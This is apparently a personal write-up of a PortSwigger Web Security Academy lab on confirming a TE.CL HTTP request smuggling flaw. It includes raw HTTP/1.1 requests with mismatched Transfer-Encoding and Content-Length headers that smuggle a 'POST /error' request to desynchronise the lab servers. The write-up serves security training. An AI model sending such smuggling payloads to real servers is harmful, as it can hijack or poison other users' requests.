---
description: >-
  TE.CL Vulnerability Confirmation via Differential Responses notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# TE.CL Vulnerability Confirmation via Differential Responses

### HTTP Request Smuggling, Confirming a TE.CL Vulnerability via Differential Responses

{% embed URL="https://portswigger.net/web-security/request-smuggling/finding/lab-confirming-te-cl-via-differential-responses" %}

The **front-end** server accepts  chunked encoding, while the **back-end** does not support it. \
The goal is to inject a masked query to the internal server, then send a request to **/** to cause a response **404 Not Found**, thus confirming the desynchronization.

Although the application allows the use of HTTP/2, the exploitable technique relies exclusively on **HTTP/1**-specific behaviors, which requires manual protocol change in Burp Repeater.

#### **Principle of TE.CL**

To test the presence of a vulnerability **TE.CL**, the fields linked to the length are manipulated. \
By voluntarily defining a **Content-Length greater** than the actual body size, one forces a shift interpreted differently by both servers. \
For example, a really 13 byte chunked body can be declared as:

```http
Content-Length: 15

3
abc
0


```

This is enough to cause desynchronization.

<figure><img src="../../.gitbook/assets/{CC10A685-F19A-40E0-B0B9-3B2F42230E3D}.png" alt=""><figcaption></figcaption></figure>

#### **Chunk Hexadecimal Encoding**

The following fragment size shall be calculated in hexadecimal:

```http
POST /error HTTP/1.1
Test: A
```

<figure><img src="../../.gitbook/assets/{410AE9D2-EFE8-47B3-ADAB-538862D59AF7}.png" alt=""><figcaption></figcaption></figure>

A first attempt is to send only the size of the chunk (4 bytes):

```http
POST / HTTP/1.1
Host: 0a69009304fd3c94803ed515004500a5.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 4

1d
POST /error HTTP/1.1
Test: A
0


```

However, this version is not treated as two separate queries by servers, which prevents proper operation.

To achieve reliable behavior, the backend must interpret the injected request as a valid HTTP request. \
The field **Content-Length** is "inflated" while sending a larger chunk:

```http
POST / HTTP/1.1
Host: 0a69009304fd3c94803ed515004500a5.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 4

38
POST /error HTTP/1.1
Content-Length: 20

testing=test
0


```

By sending this request **on two occasions**, desynchronization occurs and the attack works as expected.

<figure><img src="../../.gitbook/assets/{3D43055B-50F5-4DD2-8C08-AD1E632BF3D5}.png" alt=""><figcaption></figcaption></figure>
